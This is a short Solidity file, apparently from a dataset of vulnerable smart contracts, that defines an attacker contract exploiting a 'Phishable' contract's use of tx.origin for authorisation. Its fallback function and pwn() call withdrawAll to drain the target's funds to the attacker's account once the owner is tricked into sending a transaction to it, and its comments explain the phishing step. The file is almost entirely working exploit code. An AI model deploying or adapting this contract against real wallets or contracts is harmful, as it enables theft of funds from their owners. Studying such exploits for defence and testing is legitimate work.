pragma solidity ^0.4.24;

import "../dataset/access_control/phishable.sol";

contract PhishableAttack {
    Phishable public target;
    address public attacker;

    constructor(address _target) public {
        target = Phishable(_target);
        attacker = msg.sender; // attacker EOA receives the loot
    }

    // Victim (owner) is tricked into calling this innocent-looking function.
    // Because Phishable uses tx.origin, the drain succeeds and funds go to the
    // attacker EOA (a plain account, so transfer's 2300 gas stipend suffices).
    function () public payable {
        target.withdrawAll(attacker);
    }

    function pwn() public {
        target.withdrawAll(attacker);
    }
}
